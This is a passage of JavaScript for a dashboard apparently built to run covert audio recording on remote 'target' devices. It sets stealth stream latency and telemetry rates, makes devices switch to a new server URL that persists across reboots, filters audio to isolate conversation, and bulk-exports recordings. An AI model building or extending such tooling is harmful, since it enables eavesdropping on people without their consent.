            setCommandPipeline('error', 'NOISE_SMOOTH', `HTTP ${res.status}`);
            showToast(`Error: ${err.message}`, 'error');
        }
    } catch (e) {
        console.error('Noise suppression toggle error:', e);
        setCommandPipeline('error', 'NOISE_SMOOTH', 'Network err');
        showToast('Failed to toggle Mic Noise Smoothness', 'error');
    }
}

async function sendRemoteSwitchUrl() {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    const newUrl = (ui.remoteServerUrlInput ? ui.remoteServerUrlInput.value : '').trim();
    if (!newUrl || (!newUrl.startsWith('http://') && !newUrl.startsWith('https://'))) {
        showToast('Enter a valid HTTP/HTTPS server URL first', 'error');
        return;
    }

    openActionModal({
        icon: '🌐',
        title: 'Switch Remote Server URL?',
        desc: 'The device will immediately reconnect to this URL and persist it across reboots.',
        detail: `${clientId} -> ${newUrl}`,
        confirmText: 'Switch URL',
        onConfirm: async () => {
            const t0 = Date.now();
            setCommandPipeline('sending', 'SET_SERVER_URL');
            try {
                const res = await fetch('/api/v1/broadcasts/remote-command', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        client_id: clientId,
                        command: 'SET_SERVER_URL',
                        payload: { server_url: newUrl }
                    })
                });
                const rtt = Date.now() - t0;
                if (res.ok) {
                    const data = await res.json().catch(() => ({}));
                    setCommandPipeline(data.delivered_via_socket ? 'delivered' : 'queued', 'SET_URL', data.delivered_via_socket ? `+${rtt}ms WS` : 'Queued offline');
                    showToast(
                        data.delivered_via_socket
                            ? `🌐 Switch URL delivered live to ${clientId}!`
                            : `⏳ Socket offline — queued Switch URL for ${clientId}`,
                        data.delivered_via_socket ? 'success' : 'info'
                    );
                    if (ui.remoteServerUrlInput) ui.remoteServerUrlInput.value = '';
                } else {
                    const err = await res.json().catch(() => ({ message: res.statusText }));
                    setCommandPipeline('error', 'SET_URL', `HTTP ${res.status}`);
                    showToast(`Error: ${err.message}`, 'error');
                }
            } catch (e) {
                console.error('Switch URL error:', e);
                setCommandPipeline('error', 'SET_URL', 'Network err');
                showToast('Failed to send switch URL command', 'error');
            }
        }
    });
}

// ════════════════════════════════════════════════════════════════════════════
// DYNAMIC LATENCY CONTROLLER
// ════════════════════════════════════════════════════════════════════════════

function initStealthLatencyControls() {
    const buttons = document.querySelectorAll('.stealth-latency-btn');
    if (!buttons.length) return;

    buttons.forEach(btn => {
        btn.addEventListener('click', () => {
            const sec = parseInt(btn.dataset.seconds, 10);
            if (sec) setStealthStreamLatency(sec);
        });
    });

    if (ui.remoteClientSelect) {
        ui.remoteClientSelect.addEventListener('change', () => {
            const cid = ui.remoteClientSelect.value;
            updateTargetLockPill(cid);
            if (cid) {
                if (ui.telemetryDeviceSelect) {
                    const opt = Array.from(ui.telemetryDeviceSelect.options).find(o => o.value === cid);
                    if (opt) ui.telemetryDeviceSelect.value = cid;
                }
                loadTelemetryFiles(state.currentSession?.session_id || null, cid);
                const tel = state.telemetryByClient[cid] || state.deviceStatus.find(d => d.client_id === cid)?.last_telemetry;
                if (tel) handleLiveTelemetryMessage(tel);
            }
            renderFleetMatrix();
            fetchDeviceLatencyConfig(cid);
            loadChatMessages(cid);
            if (typeof syncSimDeviceFilterOption === 'function') syncSimDeviceFilterOption(cid);
        });
    }

    fetchDeviceLatencyConfig();
    initStealthTelemetryFreqControls();
}

function initStealthTelemetryFreqControls() {
    const buttons = document.querySelectorAll('.stealth-tel-freq-btn');
    if (!buttons.length) return;
    buttons.forEach(btn => {
        btn.addEventListener('click', () => {
            const sec = parseInt(btn.dataset.telsec, 10);
            if (Number.isFinite(sec)) setStealthTelemetryFreq(sec);
        });
    });
}

function updateStealthTelemetryFreqUI(sec) {
    const val = Number.isFinite(Number(sec)) ? Number(sec) : 0;
    document.querySelectorAll('.stealth-tel-freq-btn').forEach(b => {
        b.classList.toggle('active', parseInt(b.dataset.telsec, 10) === val);
    });
    const badge = document.getElementById('current-telemetry-freq-badge');
    if (badge) {
        badge.textContent = val <= 0 ? '🤖 Auto' : `📊 ${val}s`;
    }
}

async function setStealthTelemetryFreq(seconds) {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : '';
    updateStealthTelemetryFreqUI(seconds);
    try {
        const res = await fetch('/api/v1/broadcasts/config', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                client_id: clientId || undefined,
                config: { telemetry_interval_sec: seconds }
            })
        });
        const data = await res.json();
        if (data.status === 'success') {
            const label = seconds <= 0 ? 'Auto' : `${seconds}s`;
            showToast(`📊 Telemetry frequency set to ${label} for ${clientId || 'Target device'}`, 'success');
        } else {
            showToast('Failed to update telemetry frequency', 'error');
        }
    } catch (e) {
        console.error('Telemetry frequency update error:', e);
        showToast('Error updating telemetry frequency', 'error');
    }
}

async function fetchDeviceLatencyConfig(clientId = null) {
    try {
        const target = clientId || (ui.remoteClientSelect ? ui.remoteClientSelect.value : '');
        const url = target ? `/api/v1/broadcasts/config?client_id=${encodeURIComponent(target)}` : '/api/v1/broadcasts/config';
        const res = await fetch(url);
        if (res.ok) {
            const data = await res.json();
            const activeSec = data.config?.chunk_duration_sec || 2;
            updateStealthLatencyUI(activeSec);
            updateStealthTelemetryFreqUI(data.config?.telemetry_interval_sec ?? 0);
            if (target && data.config) {
                if (data.config.noise_suppression !== undefined) {
                    if (!state.deviceNoiseSuppression) state.deviceNoiseSuppression = {};
                    state.deviceNoiseSuppression[target] = Boolean(data.config.noise_suppression);
                    updateNoiseBadgeAndButton(Boolean(data.config.noise_suppression));
                }
                if (data.config.is_eco_mode !== undefined) {
                    if (!state.deviceEcoMode) state.deviceEcoMode = {};
                    state.deviceEcoMode[target] = Boolean(data.config.is_eco_mode);
                    updateEcoButtonState(Boolean(data.config.is_eco_mode));
                }
            }
        }
    } catch (_) { }
}

function updateStealthLatencyUI(sec) {
    const buttons = document.querySelectorAll('.stealth-latency-btn');
    buttons.forEach(b => {
        if (parseInt(b.dataset.seconds, 10) === sec) {
            b.classList.add('active');
        } else {
            b.classList.remove('active');
        }
    });

    const badge = document.getElementById('current-latency-mode-badge');
    const labels = {
        2: '⚡ 2s (Ultra-Low)',
        3: '🚀 3s (Fast)',
        5: '⚖️ 5s (Balanced)',
        10: '🔋 10s (Battery Saver)',
        30: '💤 30s (Archive Mode)'
    };
    if (badge) {
        badge.textContent = labels[sec] || `⏱️ ${sec}s`;
    }
    if (ui.latencyBadge) {
        ui.latencyBadge.textContent = `Latency: ${sec}s target`;
    }
}

async function setStealthStreamLatency(seconds) {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : '';
    updateStealthLatencyUI(seconds);

    try {
        const res = await fetch('/api/v1/broadcasts/config', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                client_id: clientId || undefined,
                config: { chunk_duration_sec: seconds }
            })
        });
        const data = await res.json();
        if (data.status === 'success') {
            const targetName = clientId || 'Target device';
            showToast(`⏱️ Stream latency set to ${seconds}s for ${targetName}! (Pipeline re-synced)`, 'success');
        } else {
            showToast('Failed to update stream latency', 'error');
        }
    } catch (e) {
        console.error('Latency update error:', e);
        showToast('Error updating stream latency', 'error');
    }
}

// ════════════════════════════════════════════════════════════════════════════
// AUDIO CONTEXT & VISUALIZER
// ════════════════════════════════════════════════════════════════════════════

let rnnoiseNode = null;
let rnnoiseLoading = false;
let rnnoiseReady = false;

async function ensureRnnoiseLoaded() {
    if (!audioCtx || !audioCtx.audioWorklet || rnnoiseReady || rnnoiseLoading) return;
    rnnoiseLoading = true;
    try {
        await audioCtx.audioWorklet.addModule('/vendor/rnnoise/workletProcessor.js');
        const hasSimd = WebAssembly.validate(new Uint8Array([
            0, 97, 115, 109, 1, 0, 0, 0, 1, 5, 1, 96, 0, 1, 123, 3, 2, 1, 0, 10, 10, 1, 8, 0, 65, 0, 253, 15, 253, 98, 11
        ]));
        const wasmUrl = hasSimd ? '/vendor/rnnoise/rnnoise_simd.wasm' : '/vendor/rnnoise/rnnoise.wasm';
        const res = await fetch(wasmUrl, { credentials: 'same-origin' });
        if (!res.ok) throw new Error(`HTTP ${res.status}`);
        const wasmBinary = await res.arrayBuffer();
        rnnoiseNode = new AudioWorkletNode(audioCtx, '@sapphi-red/web-noise-suppressor/rnnoise', {
            processorOptions: { maxChannels: 2, wasmBinary }
        });
        rnnoiseReady = true;
        updatePlayerNoiseSmoothButton();
        if (playerNoiseSmoothOn) applyPlayerNoiseFilterGraph();
    } catch (err) {
        console.warn('[audio] RNNoise WASM fallback to Speech-Focus EQ:', err);
        rnnoiseNode = null;
        rnnoiseReady = false;
        updatePlayerNoiseSmoothButton();
    } finally {
        rnnoiseLoading = false;
    }
}

function initAudioContext() {
    if (audioCtx) return;
    try {
        const AudioCtx = window.AudioContext || window.webkitAudioContext;
        try {
            audioCtx = new AudioCtx({ sampleRate: 48000 });
        } catch (_) {
            audioCtx = new AudioCtx();
        }
        analyser = audioCtx.createAnalyser();
        analyser.fftSize = 1024; // 1024 samples for silky smooth, high-resolution waveform
        analyser.smoothingTimeConstant = 0.8;
        pannerNode = audioCtx.createStereoPanner ? audioCtx.createStereoPanner() : null;
        source = audioCtx.createMediaElementSource(ui.audio);

        // Conversation-Focus EQ chain (cuts traffic/music bass -> boosts vocal presence -> trims hiss -> levels volume)
        const highpass = audioCtx.createBiquadFilter();
        highpass.type = 'highpass';
        highpass.frequency.value = 220;
        highpass.Q.value = 0.75;

        const presence = audioCtx.createBiquadFilter();
        presence.type = 'peaking';
        presence.frequency.value = 2100;
        presence.Q.value = 1.1;
        presence.gain.value = 4.0;

        const lowpass = audioCtx.createBiquadFilter();
        lowpass.type = 'lowpass';
        lowpass.frequency.value = 4000;
        lowpass.Q.value = 0.7;

        const compressor = audioCtx.createDynamicsCompressor();
        compressor.threshold.value = -24;
        compressor.knee.value = 18;
        compressor.ratio.value = 3.5;
        compressor.attack.value = 0.008;
        compressor.release.value = 0.2;

        highpass.connect(presence);
        presence.connect(lowpass);
        lowpass.connect(compressor);

        noiseFilterNodes = { highpass, presence, lowpass, compressor };

        applyPlayerNoiseFilterGraph();
        analyser.connect(audioCtx.destination);
        if (playerNoiseSmoothOn) void ensureRnnoiseLoaded();
    } catch (e) {
        console.error('Web Audio API error:', e);
    }
}

function applyPlayerNoiseFilterGraph() {
    if (!audioCtx || !source || !analyser) return;
    try {
        source.disconnect();
        rnnoiseNode?.disconnect();
        pannerNode?.disconnect();
        noiseFilterNodes?.compressor?.disconnect();
    } catch (_) { }

    const tailTarget = pannerNode || analyser;
    if (playerNoiseSmoothOn && noiseFilterNodes) {
        if (rnnoiseReady && rnnoiseNode) {
            source.connect(rnnoiseNode);
            rnnoiseNode.connect(noiseFilterNodes.highpass);
        } else {
            source.connect(noiseFilterNodes.highpass);
        }
        noiseFilterNodes.compressor.connect(tailTarget);
    } else {
        source.connect(tailTarget);
    }
    if (pannerNode) {
        pannerNode.connect(analyser);
    }
}

function updatePlayerNoiseSmoothButton() {
    if (!ui.btnNoiseSmooth) return;
    ui.btnNoiseSmooth.classList.toggle('active', playerNoiseSmoothOn);
    if (!playerNoiseSmoothOn) {
        ui.btnNoiseSmooth.textContent = '🧠 AI Speech Focus: OFF';
    } else if (rnnoiseReady) {
        ui.btnNoiseSmooth.textContent = '🧠 AI Speech Focus: ON (RNNoise + EQ)';
    } else {
        ui.btnNoiseSmooth.textContent = '🧠 AI Speech Focus: ON (EQ)';
    }
}

function togglePlayerNoiseSmooth() {
    playerNoiseSmoothOn = !playerNoiseSmoothOn;
    localStorage.setItem('stealth_player_noise_smooth', playerNoiseSmoothOn ? '1' : '0');
    initAudioContext();
    if (audioCtx && audioCtx.state === 'suspended') {
        audioCtx.resume().catch(() => { });
    }
    if (playerNoiseSmoothOn && !rnnoiseReady) {
        void ensureRnnoiseLoaded();
    }
    updatePlayerNoiseSmoothButton();
    applyPlayerNoiseFilterGraph();
    showToast(
        playerNoiseSmoothOn
            ? (rnnoiseReady
                ? '🧠 AI Speech Focus ON (RNNoise + Traffic/Music Cut EQ)'
                : '🧠 AI Speech Focus ON (Loading RNNoise + Speech EQ)')
            : '🎙️ AI Speech Focus OFF (Raw audio)',
        'info'
    );
}

function setChannelPan(panVal, activeBtn) {
    initAudioContext();
    if (audioCtx && audioCtx.state === 'suspended') {
        audioCtx.resume().catch(() => {});
    }
    [ui.btnChanBoth, ui.btnChanLeft, ui.btnChanRight].forEach(btn => btn?.classList.remove('active'));
    if (activeBtn) activeBtn.classList.add('active');

    if (pannerNode && pannerNode.pan) {
        pannerNode.pan.setValueAtTime(panVal, audioCtx.currentTime);
    }
}

function setVisualizerMode(mode) {
    state.visualizerMode = mode === 'fft' ? 'fft' : 'wave';
    document.getElementById('btn-vis-wave')?.classList.toggle('active', state.visualizerMode === 'wave');
    document.getElementById('btn-vis-fft')?.classList.toggle('active', state.visualizerMode === 'fft');
}

function startVisualizer() {
    if (!analyser || !ui.canvas) return;
    if (animationId) {
        cancelAnimationFrame(animationId);
        animationId = null;
    }
    const ctx = ui.canvas.getContext('2d');
    const bufferLength = analyser.fftSize;
    const dataArray = new Uint8Array(bufferLength);
    const freqArray = new Uint8Array(analyser.frequencyBinCount);

    let cachedWidth = ui.canvas.width;
    let cachedHeight = ui.canvas.height;

    // Linear gradient across canvas for waveform line (purple -> cyan -> emerald)
    let lineGradient = ctx.createLinearGradient(0, 0, cachedWidth, 0);
    lineGradient.addColorStop(0, '#7c5cfc');
    lineGradient.addColorStop(0.5, '#06b6d4');
    lineGradient.addColorStop(1, '#10b981');

    // Translucent gradient fill between wave and center baseline
    let fillGradient = ctx.createLinearGradient(0, 0, 0, cachedHeight);
    fillGradient.addColorStop(0, 'rgba(124, 92, 252, 0.22)');
    fillGradient.addColorStop(0.5, 'rgba(6, 182, 212, 0.12)');
    fillGradient.addColorStop(1, 'rgba(16, 185, 129, 0.02)');

    function updateGradients() {
        cachedWidth = ui.canvas.width;
        cachedHeight = ui.canvas.height;
        lineGradient = ctx.createLinearGradient(0, 0, cachedWidth, 0);
        lineGradient.addColorStop(0, '#7c5cfc');
        lineGradient.addColorStop(0.5, '#06b6d4');
        lineGradient.addColorStop(1, '#10b981');

        fillGradient = ctx.createLinearGradient(0, 0, 0, cachedHeight);
        fillGradient.addColorStop(0, 'rgba(124, 92, 252, 0.22)');
        fillGradient.addColorStop(0.5, 'rgba(6, 182, 212, 0.12)');
        fillGradient.addColorStop(1, 'rgba(16, 185, 129, 0.02)');
    }

    function draw() {
        if (!state.isPlaying) {
            if (animationId) {
                cancelAnimationFrame(animationId);
                animationId = null;
            }
            return;
        }
        animationId = requestAnimationFrame(draw);

        if (ui.canvas.width !== cachedWidth || ui.canvas.height !== cachedHeight) {
            updateGradients();
        }

        const width = ui.canvas.width;
        const height = ui.canvas.height;
        const centerY = height / 2;

        ctx.clearRect(0, 0, width, height);

        if (state.visualizerMode === 'fft') {
            analyser.getByteFrequencyData(freqArray);
            const barCount = 48;
            const usableBins = Math.min(freqArray.length, 160);
            const step = Math.max(1, Math.floor(usableBins / barCount));
            const barW = width / barCount;
            for (let b = 0; b < barCount; b++) {
                let sum = 0;
                for (let k = 0; k < step; k++) sum += freqArray[b * step + k] || 0;
                const avg = sum / step;
                const barH = Math.max(3, (avg / 255) * (height - 12));
                const ratio = b / barCount;
                ctx.fillStyle = ratio < 0.35 ? '#10b981' : (ratio < 0.72 ? '#06b6d4' : '#7c5cfc');
                ctx.fillRect(b * barW + 1.5, height - barH, Math.max(2, barW - 3), barH);
            }
            return;
        }

        analyser.getByteTimeDomainData(dataArray);

        // 1. Subtle horizontal dashed center reference line
        ctx.save();
        ctx.beginPath();
        ctx.strokeStyle = 'rgba(255, 255, 255, 0.07)';
        ctx.lineWidth = 1;
        ctx.setLineDash([4, 4]);
        ctx.moveTo(0, centerY);
        ctx.lineTo(width, centerY);
        ctx.stroke();
        ctx.restore();

        // 2. Translucent filled wave area (aura under wave)
        const sliceWidth = width / (bufferLength - 1);
        ctx.beginPath();
        ctx.moveTo(0, centerY);
        let x = 0;
        for (let i = 0; i < bufferLength; i++) {
            const v = dataArray[i] / 128.0; // 1.0 is neutral
            const y = (v * height) / 2;
            ctx.lineTo(x, y);
            x += sliceWidth;
        }
        ctx.lineTo(width, centerY);
        ctx.closePath();
        ctx.fillStyle = fillGradient;
        ctx.fill();

        // 3. Crisp glowing oscilloscope wave line
        ctx.save();
        ctx.beginPath();
        ctx.strokeStyle = lineGradient;
        ctx.lineWidth = 2.5;
        ctx.lineCap = 'round';
        ctx.lineJoin = 'round';
        ctx.shadowColor = 'rgba(6, 182, 212, 0.5)';
        ctx.shadowBlur = 10;

        x = 0;
        for (let i = 0; i < bufferLength; i++) {
            const v = dataArray[i] / 128.0;
            const y = (v * height) / 2;
            if (i === 0) {
                ctx.moveTo(x, y);
            } else {
                ctx.lineTo(x, y);
            }
            x += sliceWidth;
        }
        ctx.stroke();
        ctx.restore();
    }
    draw();
}

// ════════════════════════════════════════════════════════════════════════════
// MODALS & HELPERS
// ════════════════════════════════════════════════════════════════════════════

function openActionModal({ icon = '⚠️', title, desc, detail = '', confirmText = 'Confirm', onConfirm }) {
    const iconEl = document.getElementById('modal-icon');
    const titleEl = document.getElementById('modal-title');
    const descEl = document.getElementById('modal-desc');
    const confirmBtn = document.getElementById('modal-confirm');
    if (iconEl) iconEl.textContent = icon;
    if (titleEl) titleEl.textContent = title;
    if (descEl) descEl.textContent = desc;
    if (confirmBtn) confirmBtn.textContent = confirmText;
    if (ui.modalSessionId) ui.modalSessionId.textContent = detail;
    state.modalConfirmHandler = typeof onConfirm === 'function' ? onConfirm : null;
    ui.modalOverlay?.classList.add('active');
}

function openDeleteModal(sessionId) {
    state.deleteTargetId = sessionId;
    openActionModal({
        icon: '🗑️',
        title: 'Delete Recording Session?',
        desc: 'This will permanently delete all audio chunks and HLS streams for this session.',
        detail: `Session ID: ${sessionId}`,
        confirmText: 'Delete Permanently',
        onConfirm: null,
    });
}

function closeModal() {
    state.deleteTargetId = null;
    state.modalConfirmHandler = null;
    ui.modalOverlay?.classList.remove('active');
}

async function confirmDelete() {
    if (typeof state.modalConfirmHandler === 'function') {
        const handler = state.modalConfirmHandler;
        closeModal();
        await handler();
        return;
    }
    if (!state.deleteTargetId) return;
    try {
        const res = await fetch(`${API_DASHBOARD}/sessions/${state.deleteTargetId}`, { method: 'DELETE' });
        if (res.ok) {
            closeModal();
            fetchAllData();
            showToast('Session permanently deleted', 'success');
        }
    } catch (e) {
        console.error('Delete error:', e);
    }
}

function openDownloaderModal(hlsUrl) {
    const sessionId = (hlsUrl.match(/sessions\/([a-zA-Z0-9_-]+)/) || [])[1];
    const session = sessionId ? (state.dashboardSessions.find(s => s.session_id === sessionId) || state.sessions.find(s => s.session_id === sessionId)) : null;
    if (window.ProDownloader) {
        window.ProDownloader.open(hlsUrl, session);
    }
}

function copyStealthCurrentChunkName() {
    const el = document.getElementById('stealth-current-chunk-name');
    if (el && el.textContent) {
        navigator.clipboard.writeText(el.textContent);
        showToast('Chunk filename copied to clipboard', 'info');
    }
}

function toggleSessionSelect(sessionId, isChecked) {
    if (isChecked) selectedSessionIds.add(sessionId);
    else selectedSessionIds.delete(sessionId);
    updateBulkToolbar();
}

function updateBulkToolbar() {
    const toolbar = document.getElementById('bulk-toolbar');
    const badge = document.getElementById('bulk-selected-count');
    if (!toolbar || !badge) return;
    const count = selectedSessionIds.size;
    badge.textContent = count;
    if (count > 0) {
        toolbar.classList.add('visible');
    } else {
        toolbar.classList.remove('visible');
    }
}

// Bulk Toolbar Actions
document.addEventListener('DOMContentLoaded', () => {
    document.getElementById('btn-select-all')?.addEventListener('click', () => {
        const checkboxes = Array.from(document.querySelectorAll('.session-select-check'));
        if (checkboxes.length === 0) return;
        const allChecked = checkboxes.every(cb => cb.checked);
        checkboxes.forEach(cb => {
            const id = cb.dataset.id;
            if (!id) return;
            cb.checked = !allChecked;
            if (!allChecked) selectedSessionIds.add(id);
            else selectedSessionIds.delete(id);
        });
        updateBulkToolbar();
    });

    document.getElementById('btn-bulk-studio')?.addEventListener('click', () => {
        const selected = Array.from(selectedSessionIds);
        if (selected.length === 0) return;
        window.open(`/chunk-merger.html?session_ids=${encodeURIComponent(selected.join(','))}`, '_blank');
    });

    document.getElementById('btn-bulk-pro-download')?.addEventListener('click', () => {
        const selected = Array.from(selectedSessionIds).map(id => state.dashboardSessions.find(s => s.session_id === id) || { session_id: id });
        if (window.ProDownloader && selected.length > 0) {
            window.ProDownloader.openBatch(selected);
        }
    });

    document.getElementById('btn-bulk-audio-download')?.addEventListener('click', () => {
        const selected = Array.from(selectedSessionIds);
        if (selected.length === 0) return;
        const form = document.createElement('form');
        form.method = 'POST';
        form.action = '/api/v1/broadcasts/batch-export-zip';
        form.target = '_blank';
        const input = document.createElement('input');
        input.type = 'hidden';
        input.name = 'session_ids';
        input.value = selected.join(',');
        form.appendChild(input);
        const fmt = document.createElement('input');
        fmt.type = 'hidden';
        fmt.name = 'format';
        fmt.value = 'audio';
        form.appendChild(fmt);
        document.body.appendChild(form);
        form.submit();
        document.body.removeChild(form);
    });

    document.getElementById('btn-bulk-clear')?.addEventListener('click', () => {
        selectedSessionIds.clear();
        document.querySelectorAll('.session-select-check').forEach(cb => cb.checked = false);
        updateBulkToolbar();
    });

    // ── ZIP-First Export All Sessions (builds compressed ZIP on server before download) ──
    const btnZipAll = document.getElementById('btn-zip-all-sessions');
    const zipBanner = document.getElementById('zip-all-banner');
    const zipStatus = document.getElementById('zip-all-status');
    const zipDownload = document.getElementById('zip-all-download');
    const zipDelete = document.getElementById('zip-all-delete');
    let zipPollTimer = null;
    let activeZipJobId = '';

    const fmtMb = (bytes) => `${(Number(bytes || 0) / 1048576).toFixed(1)} MB`;

    function renderZipJob(job) {
        if (!zipBanner || !zipStatus || !zipDownload || !zipDelete) return;
        zipBanner.style.display = 'flex';
        activeZipJobId = job.job_id;
        if (job.status === 'queued' || job.status === 'building') {
            zipStatus.textContent = `📦 Zipping ${job.processed_sessions}/${job.total_sessions} sessions (${job.total_files} files, ${fmtMb(job.raw_bytes)} raw)…`;
            zipDownload.style.display = 'none';
            zipDelete.style.display = 'none';
        } else if (job.status === 'ready') {
            const savedTxt = job.compression_pct > 0 ? ` · saved ${job.compression_pct}%` : '';
            zipStatus.textContent = `✅ Ready: ${job.total_sessions} sessions (${job.total_files} files) · ${fmtMb(job.raw_bytes)} → ${fmtMb(job.zip_bytes)}${savedTxt}`;
            zipDownload.href = job.download_url;
            zipDownload.setAttribute('download', job.filename || 'all_sessions.zip');
            zipDownload.style.display = 'inline-block';
            zipDelete.style.display = 'inline-block';
            if (zipPollTimer) { clearInterval(zipPollTimer); zipPollTimer = null; }
            if (btnZipAll) btnZipAll.disabled = false;
        } else {
            zipStatus.textContent = `❌ ZIP failed: ${job.error || 'Unknown error'}`;
            zipDownload.style.display = 'none';
            zipDelete.style.display = 'inline-block';
            if (zipPollTimer) { clearInterval(zipPollTimer); zipPollTimer = null; }
            if (btnZipAll) btnZipAll.disabled = false;
        }
    }

    function pollZipJob(jobId) {
        if (zipPollTimer) clearInterval(zipPollTimer);
        zipPollTimer = setInterval(async () => {
            try {
                const res = await fetch(`/api/v1/dashboard/export-all/status/${encodeURIComponent(jobId)}`);
                if (!res.ok) { clearInterval(zipPollTimer); zipPollTimer = null; return; }
                const data = await res.json();
                if (data && data.job) renderZipJob(data.job);
            } catch { /* retry next tick */ }
        }, 1200);
    }

    btnZipAll?.addEventListener('click', async () => {
        const clientFilter = document.getElementById('client-filter')?.value || '';
        const selected = Array.from(selectedSessionIds);
        btnZipAll.disabled = true;
        if (zipBanner) zipBanner.style.display = 'flex';
        if (zipStatus) zipStatus.textContent = 'Starting server-side ZIP compression (level 9)…';
        if (zipDownload) zipDownload.style.display = 'none';
        if (zipDelete) zipDelete.style.display = 'none';
        try {
            const payload = selected.length > 0
                ? { session_ids: selected, include_telemetry: true, compression_level: 9 }
                : { client: clientFilter || undefined, include_telemetry: true, compression_level: 9 };
            const res = await fetch('/api/v1/dashboard/export-all/start', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload),
            });
            const data = await res.json();
            if (res.ok && data.job) {
                renderZipJob(data.job);
                if (data.job.status !== 'ready') pollZipJob(data.job.job_id);
            } else {
                if (zipStatus) zipStatus.textContent = `❌ ${data.message || 'Could not start ZIP job'}`;
                btnZipAll.disabled = false;
            }
        } catch (err) {
            if (zipStatus) zipStatus.textContent = `❌ ${err.message || 'Network error'}`;
            btnZipAll.disabled = false;
        }
    });

    zipDelete?.addEventListener('click', async () => {
        if (!activeZipJobId) return;
        try {
            await fetch(`/api/v1/dashboard/export-all/${encodeURIComponent(activeZipJobId)}`, { method: 'DELETE' });
        } catch { }
        activeZipJobId = '';
        if (zipBanner) zipBanner.style.display = 'none';
    });
});

async function rotateLiveSession(sessionId) {
    openActionModal({
        icon: '🔁',
        title: 'End & Start New Session?',
        desc: 'Finalizes the current live session as VOD and immediately starts a fresh live session without stopping recording.',
        detail: `Current Session: ${sessionId}`,
        confirmText: 'Start New Session',
        onConfirm: async () => {
            try {
                const res = await fetch(`/api/v1/broadcasts/${encodeURIComponent(sessionId)}/rotate`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' }
                });
                const data = await res.json().catch(() => ({}));
                if (res.ok && data.new_session_id) {
                    const wasPlayingOld = state.currentSession?.session_id === sessionId;
                    showToast(`Started new live session (${data.new_session_id.slice(0, 8)}...)`, 'success');
                    await fetchAllData();
                    if (wasPlayingOld) {
                        loadSession(data.new_session_id);
                    }
                } else {
                    showToast(data.message || 'Failed to rotate session', 'error');
                }
            } catch (e) {
                console.error('Rotate session error:', e);
                showToast('Error rotating session', 'error');
            }
        }
    });
}

async function endLiveSession(sessionId) {
    openActionModal({
        icon: '⏹️',
        title: 'End Live Session?',
        desc: 'This marks the active broadcast as ended and finalizes its VOD playlist.',
        detail: `Session ID: ${sessionId}`,
        confirmText: 'End Session',
        onConfirm: async () => {
            try {
                const res = await fetch(`/api/v1/broadcasts/${sessionId}/end`, { method: 'PUT' });
                if (res.ok) {
                    showToast('Session marked as ended', 'info');
                    fetchAllData();
                }
            } catch (e) {
                console.error('End session error:', e);
            }
        }
    });
}

async function activateSession(sessionId) {
    try {
        const res = await fetch(`/api/v1/broadcasts/${sessionId}/activate`, { method: 'PUT' });
        if (res.ok) {
            showToast('Session reactivated as LIVE', 'success');
            fetchAllData();
        }
    } catch (e) {
        console.error('Activate error:', e);
    }
}

function showToast(msg, type = 'info') {
    if (!ui.toastContainer) return;
    const toast = document.createElement('div');
    toast.className = `toast toast--${type}`;
    let icon = type === 'success' ? '✅' : (type === 'error' ? '⚠️' : 'ℹ️');
    toast.innerHTML = `<span>${icon}</span><span>${msg}</span>`;
    ui.toastContainer.appendChild(toast);
    requestAnimationFrame(() => toast.classList.add('show'));
    setTimeout(() => {
        toast.classList.remove('show');
        setTimeout(() => toast.remove(), 300);
    }, 2800);
}

function copySessionId(id) {
    if (navigator.clipboard) {
        navigator.clipboard.writeText(id).then(() => showToast(`Copied: ${id.slice(0, 8)}...`, 'success'));
    }
}

function copyHlsLink(url) {
    if (navigator.clipboard) {
        navigator.clipboard.writeText(url).then(() => showToast('Stream URL copied', 'success'));
    }
}

function formatIST(dateStr) {
    if (!dateStr) return '—';
    try {
        const d = new Date(dateStr);
        return d.toLocaleString('en-IN', { timeZone: 'Asia/Kolkata', dateStyle: 'medium', timeStyle: 'short', hour12: true });
    } catch {
        return dateStr;
    }
}

function formatTime(seconds) {
    seconds = Math.max(0, Math.floor(seconds));
    const h = Math.floor(seconds / 3600);
    const m = Math.floor((seconds % 3600) / 60);
    const s = seconds % 60;
    if (h > 0) return `${h}:${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`;
    return `${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`;
}

function formatSize(bytes) {
    if (bytes === 0) return '0 B';
    const k = 1024;
    const sizes = ['B', 'KB', 'MB', 'GB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(1)) + ' ' + sizes[i];
}

// ═══════════════════════════════════════════════════════════════════════════
// LIVE SERVER LOGS — real-time SSE log viewer for the stealth dashboard
// ═══════════════════════════════════════════════════════════════════════════

const LIVELOG_MAX_LINES = 400;
const LIVELOG_MAX_ENTRIES = 450;
const liveLogState = {
    es: null,
    paused: false,
    autoScroll: true,
    filter: 'telemetry', // Telemetry-only by default; other tabs lazy-load on click
    searchQuery: '',
    collapsed: false,
    pending: [],
    entries: [],
    seenIds: new Set(),
    lineCount: 0,
};

function liveLogApiBase() {
    // Derive the stealth route from this script's own URL:
    //   /<stealth-route>/stealth.js  ->  /<stealth-route>/
    try {
        const script = document.querySelector('script[src*="stealth.js"]');
        if (script && script.src) {
            return script.src.replace(/stealth\.js.*$/, '');
        }
    } catch (e) { /* ignore */ }
    return '/';
}

function escapeHtml(text) {
    return liveLogEscapeHtml(text);
}

async function loadTelemetryFiles(sessionId = null, clientId = null) {
    const listEl = document.getElementById('telemetry-files-list');
    if (!listEl) return;

    const targetSessionId = sessionId || state.currentSession?.session_id || '';
    const targetClientId = clientId
        || ui.telemetryDeviceSelect?.value
        || state.currentSession?.client_name
        || ui.remoteClientSelect?.value
        || '';

    if (!targetSessionId && !targetClientId) {
        listEl.innerHTML = '<span style="color:#6b7280;">Select a device or session to load offline telemetry archives.</span>';
        return;
    }

    const base = liveLogApiBase();
    try {
        const merged = new Map();

        if (targetSessionId) {
